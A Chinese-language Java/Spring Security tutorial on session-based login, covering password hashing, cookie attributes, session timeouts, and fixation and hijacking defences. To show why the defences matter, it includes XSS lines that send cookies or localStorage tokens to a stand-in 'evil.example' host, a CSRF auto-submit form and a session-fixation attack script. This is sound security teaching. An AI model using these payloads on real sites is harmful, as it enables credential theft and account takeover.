# Java 登录认证：Session 与 JWT 详细学习教程

> **2026-12-08 合并修订**：融合原 JWT 与 Web 认证教程，统一认证基础与 Token 生命周期，保留短信、扫码、SSO、TOTP、Passkey 和商城认证设计。


> 适合人群：已掌握 Java、Spring Boot、Spring MVC、HTTP 和数据库基础。  
> 学习目标：理解身份认证完整链路，能安全实现 Session 或 JWT 登录，并正确处理 Cookie、CSRF、刷新、撤销、注销和权限。  
> 安全基准：参考 JWT RFC、OWASP Cheat Sheets 与现代 Spring Security。安全配置应随框架和浏览器版本复核。  
> 本版说明：每个知识点在原文之外补充"实例"——curl 电文实验、可运行代码、攻击推演或排障演示。原文的安全边界结论（"不能做什么"）保持原样。贯穿项目 `task-api`（任务管理）与配套的 `auth.example.com`（认证服务，教学用自建）。攻击类实验均标注"仅本地隔离环境"。

## 知识地图

```text
HTTP 无状态、Cookie 与凭据
  ↓
密码认证 → Authentication → SecurityContext
  ↓
方案 A：Session ID Cookie → 服务端会话
方案 B：Bearer Access Token（JWT/opaque）
  ↓
授权、CSRF、CORS、XSS、会话固定防护
  ↓
刷新、轮换、撤销、注销、并发会话
  ↓
Spring Security 实现、测试、监控和方案选型
```

---

# 一、认证基础

## 1. 认证与授权

- 认证（Authentication）：确认用户是谁。
- 授权（Authorization）：确认用户能做什么。
- 会话管理（Session Management）：在后续请求中恢复已认证身份。

登录成功不等于拥有全部权限。每个资源仍需授权检查。

实例：四连 curl 看"认证过了但授权被拒"（401 与 403 的实战首秀）。

```bash
# ① 未登录访问受保护资源
curl -i localhost:8080/api/tasks
# HTTP/1.1 401 ... WWW-Authenticate: Bearer        ← 认证缺失

# ② 带上 alice 的有效凭据(认证成功)
curl -i -H 'Authorization: Bearer eyJhbGciOi...' localhost:8080/api/tasks
# HTTP/1.1 200 [alice 自己的任务列表]               ← 认证+授权都过

# ③ alice 访问管理员接口(认证过, 授权被拒)
curl -i -H 'Authorization: Bearer eyJhbGciOi...' -X DELETE localhost:8080/api/admin/users/9
# HTTP/1.1 403                                     ← 不是 401! 身份明确,权限不够

# ④ alice 访问 bob 的任务(对象级授权)
curl -i -H 'Authorization: Bearer eyJhbGciOi...' localhost:8080/api/tasks/7
# HTTP/1.1 403 (任务属于 bob)                       ← 109 节的对象级检查
# 同一个 Token, 四种结果 — "认证一次, 授权每次": 权限按资源逐个判
```

## 2. 身份、凭据和主体

- Identity：用户名、用户 ID 等身份。
- Credential：密码、验证码、证书、Token。
- Principal：认证后的主体。
- Authority/Role/Scope：授权属性。

密码是证明身份的秘密，不应成为后续每次请求的凭据。

实例：四个术语在一条登录请求/响应里的落点。

```text
POST /api/auth/login
{"username":"alice","password":"..."}          ← username = Identity(她是谁)
                                               ← password = Credential(证明一次)
响应: access_token = eyJhbGciOi...
      payload: {"sub":"user-42",              ← sub = 认证后的主体标识(Principal 的来源)
                "scope":"task.read"}          ← scope = Authority(授权属性)

后续请求:
Authorization: Bearer eyJhbGciOi...           ← Token 换岗成为"每请求凭据"
                                               ← 密码从此不再出现(正文红线的落地)

Spring 侧的对应:
Authentication.getName()        → "user-42"    (Principal)
Authentication.getAuthorities() → [SCOPE_task.read]  (Authority)
```

## 3. HTTP 无状态

HTTP 请求天然彼此独立。服务端要识别后续请求，需要客户端携带某种凭据：

```text
Session：Cookie 中携带随机 Session ID
Token：Authorization Header 或安全 Cookie 中携带 Token
```

实例：同一接口在三种携带方式下的电文对照（"无状态"的直观证据）。

```bash
# 方式① 无凭据 — 每个请求对服务器都是陌生人
curl -i localhost:8080/api/tasks
# 401 (服务器: 我不知道你是谁)

# 方式② Session Cookie
curl -i localhost:8080/api/tasks -H 'Cookie: SESSION=7fA3x9...'
# 200 (服务器: 查我的 Session 表 → 这个 ID 属于 alice)

# 方式③ Bearer Token
curl -i localhost:8080/api/tasks -H 'Authorization: Bearer eyJhbGciOi...'
# 200 (服务器: 验签名/claims → 这是我签给 user-42 的 Token)
# ②③ 的共同点: "你是谁"全部来自本次请求携带的信息 — HTTP 本身不记得上一个请求
```

## 4. 典型登录流程

```text
用户提交用户名/密码
  ↓ HTTPS
服务端查用户 + PasswordEncoder.matches
  ↓
检查账户状态/MFA/风控
  ↓
创建 Session 或签发 Token
  ↓
后续请求恢复 Authentication
  ↓
执行授权检查
```

实例：给流程图的每一步配上"日志对号"（Spring Security 的 DEBUG 视角）。

```yaml
logging:
  level:
    org.springframework.security: DEBUG     # 开发期专用, 生产关闭
```

```text
# 一次 POST /login 的 DEBUG 日志(节选, 竖线注释对流程步骤):
Attempting to authenticate ...              ← ① 提交凭据
Found user 'alice'                          ← ② UserDetailsService 查到
Password matches                            ← ②' PasswordEncoder.matches=true
Account is not locked/expired/disabled      ← ③ 账户状态检查
SecurityContextHolder ... Authentication    ← ④ 构建 Authentication
Session changed its id ...                  ← ④' Session Fixation 防护(28节!)
Saved SecurityContext to session            ← ④'' 持久化(会话/Token 的分叉点)

# 后续请求(⑤⑥):
Retrieved SecurityContext from session       ← ⑤ 恢复身份
Authorization filter ... hasRole('USER')     ← ⑥ 授权检查
→ 一张流程图 × 一段日志: 每一步都有可观察的现场
```

## 5. 401 与 403

- `401 Unauthorized`：未提供有效认证，通常包含 `WWW-Authenticate`。
- `403 Forbidden`：身份已确认，但无权限。

不要把所有安全失败都返回 401，也不要用 200 包装错误。

实例：三种错误风格的真实电文（第三种是常见反面）。

```bash
# 风格A 401(正确): 未认证
HTTP/1.1 401
WWW-Authenticate: Bearer error="invalid_token"      ← 告诉客户端该补什么
{"title":"Unauthorized","detail":"缺少或无效的访问令牌"}

# 风格B 403(正确): 认证了但不行
HTTP/1.1 403
{"title":"Forbidden","detail":"没有删除该用户的权限"}

# 风格C 200 包装(反面, SPA 时代常见):
HTTP/1.1 200
{"code":403,"success":false,"msg":"无权限"}
# 危害: 网关/监控的 4xx 统计全失效; HTTP 语义层"看起来全成功";
#      前端拦截器无法用标准状态码分支 — 安全语义也是 API 契约的一部分
```

## 6. HTTPS 是前提

Session ID、Bearer Token 都是持有者凭据：谁拿到谁可能使用。必须全程 HTTPS，避免中间人窃取。Secure Cookie 只有在 HTTPS 才会正常发送（localhost 有特殊处理）。

实例：一次明文 HTTP 抓包看到的东西（为什么"前提"不是口号）。

```bash
# 实验准备: 本地起 HTTP 服务(仅实验!), 用 tcpdump/wireshark 抓 lo0
# 在另一终端登录:
curl -X POST http://localhost:8080/api/auth/login \
     -H 'Content-Type: application/json' -d '{"username":"alice","password":"P@ss"}'

# 抓包结果(明文可见!):
# POST /api/auth/login HTTP/1.1
# {"username":"alice","password":"P@ss"}        ← 密码裸奔
# HTTP/1.1 204
# Set-Cookie: SESSION=7fA3x9...                  ← Session ID 裸奔
# 同一条 TCP 流里换 HTTPS(tls)再抓: 只看到 TLS 握手与密文 — 上面两样全部消失
# → Token/Session 的所有后续安全设计(HttpOnly/SameSite/...)都建立在
#   "传输层没被偷听"之上 — 这就是"前提"的分量
```

---

# 二、密码认证

## 7. 密码不能明文存储

数据库只保存专用密码哈希：

```text
password_hash = algorithm(parameters, salt, password)
```

使用 BCrypt、Argon2、PBKDF2、scrypt 等专用慢算法。不要使用 MD5、SHA-1 或单次 SHA-256。

实例：三种存储方式的数据库泄露对照（同一份数据，三种命运）。

```text
情景: 数据库备份泄露, 攻击者拿到 users 表

存储方式A 明文:      password = "P@ssw0rd!"
  → 攻击者直接登录所有账户(零成本) — 还要考虑撞库(其他网站同密码)

存储方式B MD5:       password = md5("P@ssw0rd!") = 0xf221...  
  → 查彩虹表/暴力 GPU(每秒百亿次) → 常见密码分钟级还原
   
存储方式C BCrypt(cost=12):
  password_hash = "$2a$12$Xk29...(60字符)"
  → 每次尝试 ~250ms(慢哈希+盐) → 同样算力下慢 9~10 个数量级
  → 且每个用户盐不同 → 不能预计算表 → 逐个攻击
  → 用户改用强密码的时间窗口内, 哈希大概率仍安全
→ "专用慢算法"的"慢"就是买给用户的安全时间
```

## 8. Spring PasswordEncoder

```java
@Bean
PasswordEncoder passwordEncoder() {
    return PasswordEncoderFactories.createDelegatingPasswordEncoder();
}
```

```java
String hash = encoder.encode(rawPassword);
boolean matched = encoder.matches(rawPassword, hash);
```

Delegating 格式带算法标识，便于逐步升级。

实例：encode 输出的解剖 + 两个直观行为实验。

```java
PasswordEncoder encoder = PasswordEncoderFactories.createDelegatingPasswordEncoder();

String h1 = encoder.encode("P@ssw0rd!");
System.out.println(h1);
// {bcrypt}$2a$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy
//  ↑算法id  ↑bcrypt版本 ↑cost=10 ↑盐(22字符) ↑哈希(31字符)

System.out.println(encoder.encode("P@ssw0rd!"));
// {bcrypt}$2a$10$e3US...(完全不同!)     ← 实验①: 同密码两次编码结果不同
//                                          (随机盐 — 彩虹表失效的机制)
System.out.println(encoder.matches("P@ssw0rd!", h1));  // true   ← 实验②: 盐在哈希里
System.out.println(encoder.matches("wrong", h1));      // false      matches 自己取盐比对
// Delegating 的价值: 旧库里有 {sha256} 前缀的旧哈希? matches 仍能验;
// 验过即可顺手升级(10节) — 算法标识让"多种算法共存"成为可能
```

## 9. Salt 与 Pepper

- Salt：每个密码独立随机值，通常由编码器生成并包含在哈希中。
- Pepper：应用级额外秘密，可放秘密管理系统，不放数据库。

Pepper 增加运维与轮换复杂度，不应自创哈希格式。

实例：salt 在 bcrypt 里的"藏身处"与 pepper 的假想结构对照。

```text
Salt(内置, 无需自己管):
  $2a$10$ | N9qo8uLOickgx2ZMRZoMye | IjZAgcfl7p92ldGxad68LJZdL17lhWy
              ↑ 这 22 字符就是盐        ↑ 哈希(输入=盐+密码)
  验证时 matches 从存储串里切出盐再算 — 所以"盐丢失"问题不存在

Pepper(如果真要用, 形态是这样的):
  password_hash = bcrypt(password + appPepper)     ← appPepper 来自环境变量/KMS
  泄露场景差异: 攻击者拿到数据库(无 pepper) → 哈希不可离线验证 ✓
  代价(正文警告): pepper 轮换=全用户重置; 多应用共享时管理混乱;
                 且必须自己在 bcrypt 外面拼接(自创格式!) — 所以默认"不用"
→ 记忆: salt 免费且必需(编码器自带); pepper 贵且可选(默认不加)
```

## 10. 哈希升级

用户登录成功时检查当前哈希参数是否过旧，重新编码并更新。这样无需强制所有用户同时改密码。

实例：升级检查的完整代码（登录路径上的"顺路升级"）。

```java
@Service
public class LoginService {
    private final PasswordEncoder encoder;
    private final UserRepository users;

    public boolean login(String username, String rawPassword) {
        UserAccount account = users.findByUsername(username).orElse(null);
        if (account == null) {
            // 11节: 用户不存在也做一次假哈希(时间侧信道)
            encoder.matches(rawPassword, DUMMY_HASH);
            return false;
        }
        if (!encoder.matches(rawPassword, account.passwordHash())) {
            return false;
        }

        // 登录成功 → 检查是否需要升级(10节的正文落地):
        String stored = account.passwordHash();
        boolean oldAlgorithm = stored.startsWith("{sha256}") || stored.startsWith("{md5}");
        boolean weakCost = stored.startsWith("{bcrypt}$2a$06$");   // cost=6 太弱
        if (oldAlgorithm || weakCost) {
            String upgraded = encoder.encode(rawPassword);          // 当前最强配置
            users.updatePasswordHash(account.id(), upgraded);
            auditLog.record("hash-upgraded", account.id());          // 审计: 升级事件
        }
        return true;
    }
    private static final String DUMMY_HASH =
            "{bcrypt}$2a$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy";
}
// 效果: 用户无感知; N 周内活跃用户全部迁移到新参数;
//      长期不登录的用户保留旧哈希 — 若有硬性期限, 到期强制重置(业务决策)
```

## 11. 登录错误信息

对外统一“用户名或密码错误”，避免枚举账户。内部日志可区分原因，但不得记录密码。

实例：同一个失败，内外两种说法。

```bash
# 对外(响应体): 用户不存在/密码错/账户禁用 全部一个说法
curl -s -X POST localhost:8080/api/auth/login -d '{"username":"bob","password":"x"}'
# {"message":"用户名或密码错误"}          ← bob 存不存在? 攻击者无从得知

# 反面(枚举现场): 若返回 "用户不存在" vs "密码错误"
# 攻击脚本: 批量试用户名 → 凡返回"密码错误"的 = 有效账户 → 再对这批撞密码
# 账户枚举把"全空间攻击"缩小成"已知账户攻击" — 帮攻击者省了 90% 力气
```

```java
// 对内(日志): 可区分, 但字段有讲究
log.warn("登录失败 username={} reason={} ip={}",
        username, "BAD_CREDENTIALS" /* 或 USER_NOT_FOUND */, clientIp);
// ✗ log.warn("登录失败 password={}", rawPassword);      — 密码绝不进日志(124节)
// ✗ log.info("用户{}不存在", username);  级别/内容都不对 — reason 用分类码足够
```

## 12. 暴力破解防护

- 按账号和来源限流。
- 指数延迟或临时锁定。
- 异常设备/地区风控。
- MFA。
- 安全审计和告警。

只按 IP 限流会误伤共享网络，也容易被分布式攻击绕过。

实例：按"账号+IP"双键限流的实现（Bucket4j 风格，教学版）。

```java
@Component
public class LoginRateLimiter {
    // 双键: 同一账号最多 5 次/5分钟(防定向爆破);
    //      同一 IP 最多 30 次/5分钟(防批量试号) — 两个桶各自独立计数
    private final LoadingCache<String, AtomicInteger> attempts = Caffeine.newBuilder()
            .expireAfterWrite(Duration.ofMinutes(5))
            .build(k -> new AtomicInteger());

    public void checkAndRecord(String username, String ip) {
        int byUser = attempts.get("u:" + username).incrementAndGet();
        int byIp = attempts.get("ip:" + ip).incrementAndGet();
        if (byUser > 5)  throw new AccountLockedTemporarily(username);
        if (byIp > 30)   throw new TooManyAttemptsFromIp(ip);
        // "只按 IP"的两种翻车(正文):
        //   公司 NAT 出口几百人共用 → 30 次上限误伤全员
        //   攻击者僵尸网络 1000 IP → 单 IP 计数永远不超 — 双键缺一不可
    }
    public void reset(String username) { attempts.invalidate("u:" + username); }
    // 登录成功时清零; 失败保留计数(窗口 5 分钟自然过期)
}
// 锁定的进化: 连续失败 → 锁 15 分钟 → 指数延长(30m/2h) → 触发 MFA 强制 —
//            注意"锁定"本身可被滥用(恶意锁别人的号) → 高安全场景改用"失败后延迟响应"
```

## 13. MFA

密码之外再要求一次性验证码、安全密钥或 Passkey。短信验证码抗攻击能力有限，重要系统优先 TOTP/WebAuthn 等。

实例：TOTP 的一次验证流程 + 短信为何排后。

```text
TOTP(时间基础一次性密码, 如 Google Authenticator):
注册期: 服务端生成随机密钥 → 二维码给用户 App 扫描(App 与服务器共享密钥)
登录期: ①密码验证通过 → ②要求输入 App 上 6 位数字
        App: 数字 = HMAC(共享密钥, 当前30秒时间片) 截断
        服务端: 同公式算一遍比对(±1 窗口容差时钟偏差)
特性: 数字 30 秒一换; 截获一个只能用一次且很快作废; 无第三方依赖

短信为什么"抗攻击有限"(正文):
  拦截短信(SIM swap/伪基站)成本低于攻破 TOTP 密钥;
  交付不确定(延迟到过期后到达) → 可用性也差
  → 定位: 兜底选项(无智能机的用户), 而非首选因子

WebAuthn/Passkey(下一代): 私钥在设备安全芯片, 钓鱼站域名不匹配即失败 —
  抗钓鱼优于 TOTP, 新系统优先评估
```

---

# 三、Cookie 基础与安全

## 14. Set-Cookie

```http
Set-Cookie: __Host-SESSION=random-id; Path=/; Secure; HttpOnly; SameSite=Lax
```

浏览器后续自动发送符合范围的 Cookie。

实例：一次登录的 Set-Cookie/回传电文（Cookie 的完整生命周期）。

```bash
# ① 登录, 保存 cookie 到 jar:
curl -v -c cookies.txt -X POST localhost:8080/login \
     -d 'username=alice&password=...' 
# < Set-Cookie: SESSION=7fA3x9kQ...; Path=/; Secure; HttpOnly; SameSite=Lax
#   curl 把它写进 cookies.txt(浏览器等价物)

# ② 后续请求自动回传(-b):
curl -v -b cookies.txt localhost:8080/api/tasks
# > Cookie: SESSION=7fA3x9kQ...              ← 浏览器"自动携带"的模拟
# HTTP/1.1 200

# ③ 范围外不回传:
curl -v -b cookies.txt https://other.example.com/api   # 不带(域不符)
# 手动实验的价值: -v 的 ">" 行就是浏览器每请求默默做的事 —
#                后续所有 Cookie 属性(Secure/SameSite/Path)都在改这条回传规则
```

## 15. HttpOnly

禁止 JavaScript 通过 `document.cookie` 读取，降低 XSS 直接窃取凭据的风险。但 XSS 仍可借用户身份发请求，所以必须继续防 XSS。

实例：两种 Cookie 在浏览器控制台的对照（一分钟实验）。

```text
准备: 两个 Cookie — SESSION(HttpOnly) 和 theme(普通)

浏览器 DevTools 控制台:
> document.cookie
"theme=dark"                          ← 只能看到普通 Cookie!
                                       SESSION 被 HttpOnly 挡住(读取返回空)

XSS 攻击视角(正文"但"字的落地):
<script>fetch('https://evil.example/?c='+document.cookie)</script>
 → 只偷到 theme=dark — SESSION 偷不走 ✓(HttpOnly 的功劳)
<script>fetch('/api/tasks',{credentials:'include'})</script>
 → 但! XSS 代码直接在用户页面里"以用户身份"发请求 — Cookie 自动附上!
   偷不走 ≠ 用不了 → 121 节"必须继续防 XSS"的机理
```

## 16. Secure

仅通过 HTTPS 发送。它不加密 Cookie 在客户端的存储，也不能替代 HttpOnly。

实例：HTTP 请求下 Secure Cookie 的"沉默"（抓包对照）。

```text
实验: Cookie 带 Secure, 分别用 https/http 访问
HTTPS 请求: > Cookie: SESSION=7fA3x9...     ✓ 回传
HTTP  请求: (请求头里没有 Cookie!)           ✗ 浏览器拒绝在明文信道发送

两个边界(正文):
① 不加密本地存储: 木马读浏览器 Cookie 文件仍能拿到 — Secure 管的是"传输时发不发"
② 与 HttpOnly 互补: Secure 防网络窃听, HttpOnly 防 JS 读取 — 各管一段, 缺一漏一段
localhost 例外: 本地 http://localhost 的 Secure Cookie 可发送(开发便利), 上线即真严
```

## 17. SameSite

- Strict：跨站通常不发送，保护强但可能影响外部跳转登录。
- Lax：顶级安全导航等有限场景发送，常见默认选择。
- None：跨站发送，必须同时 Secure。

SameSite 是 CSRF 防御层之一，不一定替代 CSRF Token。

实例：三档属性的跨站行为矩阵（一个 evil 页面测三档）。

```html
<!-- evil.example 上的攻击页(本地实验环境) -->
<img src="http://localhost:8080/api/transfer?to=attacker">
<form action="http://localhost:8080/api/transfer" method="POST" id="f">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.getElementById('f').submit();</script>
```

```text
受害者已登录 localhost:8080(三种 SameSite 各一个 Cookie), 打开攻击页:

Cookie 属性             GET(img)      POST(form)    结论
SameSite=Strict         不发送        不发送        全隔离(外部链接跳入也要重登录)
SameSite=Lax            发送!         不发送        默认档: 挡写操作(GET 仍可达)
SameSite=None;Secure    发送          发送          全放行 — 必须配 CSRF Token!

Lax 档的"顶级导航例外": 用户点 <a href> 跳到站点本身时 Cookie 会带 — 
  所以"从邮件链接点进已登录站点"体验正常(Strict 会让你重新登录)
→ "SameSite 是 CSRF 防御层之一"的精确含义: Lax 挡住了上表的 POST,
   但旧浏览器/子域/特殊导航仍有缝隙 → Token 仍是正式防线(46节)
```

## 18. Domain

不设置 Domain 时是 Host-only Cookie，范围更小。设置 `.example.com` 会发送给子域，任一受攻击子域可能扩大风险。

实例：两种 Domain 设置的发送范围对照。

```text
Set-Cookie: SESSION=x; Domain=.example.com
→ 发送给: app.example.com / blog.example.com / evil-child.example.com(所有子域)

Set-Cookie: SESSION=x; (不设 Domain)
→ Host-only: 仅 example.com 精确匹配, 子域不送

风险链(正文"任一受攻击子域"):
  blog.example.com 有 XSS → 偷不到 Cookie(HttpOnly) 但:
  在 blog 子域发请求 → 浏览器带上 SESSION(它属于 .example.com 范围!)
  → 子域被攻破 = 主站会话暴露
→ 判据: 子域全都自己控制且安全 → 可用 .example.com(单点登录便利);
       存在不可信子域(UGC/CNAME 托管) → 一律 Host-only(不设 Domain)
```

## 19. Path

限制发送路径，但不是安全隔离边界。同源脚本仍可能访问其他路径。认证 Cookie 常用 `/`，刷新 Cookie 可按接口缩小路径。

实例：Path 的"缩小攻击面但非隔离"双面演示。

```text
Set-Cookie: __Host-REFRESH=r1x...; Path=/api/auth/refresh; Secure; HttpOnly
→ 正常回传: POST /api/auth/refresh ✓
→ 不回传:   POST /api/tasks ✗ (路径外)
→ 缩小的面: 业务 API 请求里刷新令牌不出场 → 被业务接口日志/代理误抄的机会消失

为什么"不是安全边界"(正文):
同源页面(同协议+域+端口)的 JS, 虽然读不到 HttpOnly Cookie,
但可以直接 fetch('/api/auth/refresh') — 浏览器会带上(路径匹配)!
→ Path 减少的是"意外暴露面"(日志/第三方资源请求), 不防"主动恶意"
→ 认证 Cookie 用 / : 全站都要恢复身份, 窄了功能就断 — 这是功能选择不是安全选择
```

## 20. Max-Age 与 Expires

- Session Cookie：浏览器会话结束时通常删除，但浏览器恢复功能可能保留。
- 服务端会话过期才是最终安全边界，不能只信任浏览器删除。

实例：浏览器"复活"的场景清单（为什么不能信客户端删除）。

```text
场景① 浏览器崩溃恢复: 重启后"恢复标签页" → Session Cookie 可能一起回来
场景② 移动端浏览器: "会话结束"概念模糊, App 切后台几天再开 Cookie 还在
场景③ 用户从不关浏览器(桌面常态): Session Cookie 事实上常驻

→ 正文结论的落地: 服务端 Idle/Absolute Timeout(27节) 才是"过期"的裁判
实验: 拿昨天的 Cookie 访问:
curl -b 'SESSION=old...' localhost:8080/api/tasks
# 401 ← 服务端 Redis 里它已过期/被删 — 浏览器"记得"没用
#     安全时钟永远在服务端, Cookie 的删除只是"建议"
```

## 21. Cookie 前缀

- `__Secure-`：要求 Secure。
- `__Host-`：要求 Secure、Path=/、不能设置 Domain，提供更强 host 边界。

浏览器支持差异存在，服务端仍需正确设置属性。

实例：前缀的"声明式约束"如何挡下 Cookie 注入（对比实验）。

```text
__Host- 前缀的浏览器强制规则:
Cookie 名以 __Host- 开头时, 浏览器拒绝接受不满足以下条件的 Set-Cookie:
  必须 Secure + Path=/ + 不得有 Domain

挡下的攻击(Cookie 注入/影子 Cookie):
子域 attacker.example.com 试图设置 Domain=.example.com 的伪 SESSION
→ 若你的真 Cookie 叫 __Host-SESSION: 伪 Cookie 无法用这个名字(规则不满足被拒)
→ 客户端脚本/代理想改写属性行为? 名字本身就锁死了属性
限制: 浏览器支持差异存在 → 服务端照常设置全部属性(正文), 前缀是"额外一层"
→ 命名纪律: 认证 Cookie 一律 __Host-SESSION, 刷新 __Host-REFRESH
```

## 22. 不要存认证凭据到 Web Storage

`localStorage` 和 `sessionStorage` 可被同源 JavaScript 读取，一次 XSS 就可能导出 Session ID、JWT 或 Refresh Token。浏览器凭据优先 HttpOnly Cookie 或 BFF 模式。

实例：localStorage 方案在 XSS 下的"整仓搬家"现场（仅本地实验）。

```text
常见 SPA 反面实现:
登录响应 → localStorage.setItem('access_token', 'eyJhbG...')
请求拦截器 → header 里带上 localStorage.getItem('access_token')

XSS(哪怕一个未转义的评论框)注入一行:
fetch('https://evil.example/steal?t=' + localStorage.getItem('access_token')
      + '&r=' + localStorage.getItem('refresh_token'))
→ 攻击者服务器收到: 可用的 access(5分钟) + 可用的 refresh(数天!) ← 最贵的失窃
→ 对比 15 节: HttpOnly Cookie 下同样 XSS 只能"借用"不能"带走"(攻击窗口=用户在线期间)

三种正确姿势(72节展开): BFF(最优) / HttpOnly Cookie(配 CSRF) / 仅内存+HttpOnly刷新
```

---

# 四、Session 认证原理

## 23. Session 是什么

服务端保存会话状态，客户端只保存高熵随机 Session ID：

```text
Cookie SESSION=7fA...x9
             ↓
Session Store
7fA...x9 → userId=42, roles=[USER], createdAt, lastAccess
```

Session ID 不能含用户信息或可预测序号。

实例：两个"坏 ID"为什么坏（熵的可计算视角）。

```text
坏 ID 形态① 自增序号: SESSION=100042
  攻击者: 改成 100041/100043 逐个试 → 会话劫持变成遍历游戏
  高熵版: 128 位随机 → 猜中下一个的代价 2^128(不可行)

坏 ID 形态② 编码了信息: SESSION=base64(userId=42;role=USER)
  攻击者: 改成 base64(userId=1;role=ADMIN) → 自助提权!
  (经典反面: 早期框架把状态编码进 Cookie — 一行 base64 就改了权限)

高熵的样子: SESSION=7fA3x9kQp2Wv8mN4tR6yB1cD5eG0hJ3l
  生成: SecureRandom.getInstanceStrong().nextBytes(new byte[32]) → Base64
  Spring Session 默认即此 — "不自己发明 ID 生成"是纪律
```

## 24. 登录创建会话

```text
POST /login
→ 验证密码
→ 生成全新 Session ID
→ 保存 SecurityContext
→ Set-Cookie
```

认证前若已有匿名会话，登录成功必须更换 ID，防止 Session Fixation。

实例：登录前后的 Session ID 对照实验（Spring Security 默认已做）。

```bash
# ① 先匿名访问(获得一个"游客" Session):
curl -v -c jar.txt localhost:8080/
# > Set-Cookie: SESSION=aaaa1111...

# ② 用同一个 jar 登录:
curl -v -c jar.txt -b jar.txt -X POST localhost:8080/login \
     -d 'username=alice&password=...'
# > Set-Cookie: SESSION=bbbb2222...               ← ID 变了!

# ③ jar.txt 里最终只剩 bbbb2222:
cat jar.txt | grep SESSION
# SESSION  bbbb2222...
# 登录前的 aaaa1111 作废 — 攻击者若预先埋了 aaaa1111, 登录后它已是废票(28节)
```

## 25. 后续请求

```text
浏览器自动带 Cookie
→ Session Filter 查会话
→ 恢复 Authentication
→ Controller/Service 授权
```

实例：Redis 侧的“恢复”现场（存储视角看这四步）。

```bash
# Spring Session Redis 下, 每个会话在 Redis 里长这样:
redis-cli keys 'spring:session:sessions:*'
# 1) "spring:session:sessions:7fA3x9..."(Hash)

redis-cli hgetall spring:session:sessions:7fA3x9...
# creationTime        1758900000000
# lastAccessedTime    1758903600000      ← 27 节 Idle 计时器
# maxInactiveInterval 1800                ← 30 分钟(秒)
# sessionAttr:SPRING_SECURITY_CONTEXT
#   @ByteArrayRedisSerializer..SecurityContextImpl
#       [Principal: User(alice,...authorities=[ROLE_USER])]   ← 恢复的源头

# 一次 GET /api/tasks 的完整链:
# Cookie: SESSION=7fA3x9 → SessionRepositoryFilter 查上面这个 Hash
#   → 反序列化 SPRING_SECURITY_CONTEXT → 塞进 SecurityContextHolder
#   → Controller 里 principal == alice("从天而降"的真相)
```

## 26. Session 内容

只保存必要的小型状态：用户 ID、安全上下文、少量流程信息。不要存：

- JPA 实体。
- 大型列表/文件。
- 明文密码/Token。
- 无法稳定序列化的对象。

实例：一个“臃肿 Session”引发的连锁事故（148 节的预演）。

```text
反面演化史(某教学项目的真实轨迹):
v1: session.setAttribute("userId", 42)                       — 健康
v2: 图省事: setAttribute("user", userJpaEntity)               — 实体进会话
v3: 实体加了懒加载字段 → Redis 序列化时炸/体积暴涨
v4: 又塞了 "cart", List<Order>(50 条) → 单会话 200KB
v5: 1 万在线 → Redis 2GB; 每请求序列化反序列化 200KB → p99 涨到 400ms
v6: 部署改了 User 字段 → 全量旧 Session 反序列化失败(148节现场) → 强制全员重登

修复原则(对照本节清单):
存: userId/username/roles/流程标记(OAUTH2_PENDING 之类)
取: 业务数据每次查库(有缓存就配缓存, 别拿会话当缓存)
```

## 27. Idle Timeout 与 Absolute Timeout

- Idle：一段时间无活动过期。
- Absolute：无论是否活跃，到最长生命周期必须重新认证。

高风险操作还可要求近期重新认证。

实例：两类超时的配置与曲线形态。

```yaml
server:
  servlet:
    session:
      timeout: 30m            # Idle(实际由 Spring Session 管理)
spring:
  data:
    redis: { host: localhost }
  session:
    timeout: 30m              # Idle: 30 分钟无访问
app:
  session:
    absolute-timeout: 12h     # Absolute: 最长 12h 必须重登(需自己实现, 见下)
```

```java
// Absolute Timeout 的教学实现(登录时盖章, 每次校验):
session.setAttribute("authTime", Instant.now());
// 恢复身份的 Filter 里:
Instant authTime = (Instant) session.getAttribute("authTime");
if (authTime.isBefore(Instant.now().minus(Duration.ofHours(12)))) {
    session.invalidate();                       // 活跃用户也强制重登
    throw new AuthenticationExpiredException();
}
// 两类超时的行为曲线(用户活跃度 vs 过期):
// Idle 30m:  活跃用户永不触发 / 离开 30m 的下一次访问触发
// Absolute 12h: 上班族每天早上都要登录一次 — 盗取的 Session 最长活 12h
// 高风险加层: 转账前检查 authTime 距今 > 30m → 要求重新输密码(正文第三句)
```

## 28. Session Fixation

攻击者先让受害者使用已知 Session ID，受害者登录后若 ID 不变，攻击者可复用。登录成功必须 changeSessionId 或迁移到新 Session。

实例：完整攻击剧本 + 框架修复点（仅本地实验复现）。

```text
== 攻击剧本(修复前) ==
① 攻击者访问目标站, 拿到一个未登录 Session: SID=xyz123
   (或诱导: 发链接 http://bank.example/;jsessionid=xyz123 给受害者 — URL 传 ID 的旧形态)
② 受害者点击/被诱导, 浏览器开始使用 SID=xyz123(尚未登录)
③ 受害者在 SID=xyz123 上登录成功 → 服务器把 alice 绑定到 xyz123(ID 没换!)
④ 攻击者用 SID=xyz123 访问 → 服务器: 这是 alice → 冒充成功 ✗

== 修复后(24 节实验的电文级解释) ==
③' 登录成功瞬间: Spring Security 调 request.changeSessionId("new...")
    → xyz123 作废, 新 ID 只在受害者浏览器里
④ '攻击者再拿 xyz123 → 401(它已是废票) ✓

Spring 配置显式声明(默认即此, 明示意图):
http.sessionManagement(s -> s.sessionFixation().changeSessionId());
// 三种策略: changeSessionId(现代默认, 保留属性换ID) /
//          migrateSession(拷贝到全新会话) / newSession(不拷贝)
// 纪律: 不要 none() — 关掉它 = 重新打开上面的剧本
```

## 29. Session Hijacking

Session ID 被窃取后可冒充用户。防护：HTTPS、Secure、HttpOnly、SameSite、短期限、轮换、XSS 防御、风险检测和关键操作二次认证。

实例：一次“劫持成功”与三道防线的拦截率（防护矩阵）。

```text
劫持途径                未经防护         加哪道防线
公共 WiFi 明文监听       ✗ 劫持成功      HTTPS+Secure(16节: HTTP 下不发送)
XSS 偷 document.cookie  ✗ 劫持成功      HttpOnly(15节: 读不到)
恶意子域注入 Cookie      ✗ 伪造成功      __Host- 前缀(21节)
攻击页借身份发请求       ✗ 冒用成功      SameSite+CSRF(17/45节)
偷到后长期使用           ✗ 持续冒充      Idle/Absolute(27节: 自然过期)
                                          + 轮换: 敏感操作后 changeSessionId
                                          + 风险检测: 换 IP/UA 触发重认证(140节告警)
                                          + 关键操作二次密码(27节)

纵深含义: 每道防线只挡一条途径 — 所以清单这么长; 
         "我们有 HTTPS" 从来不等于"会话安全"
```

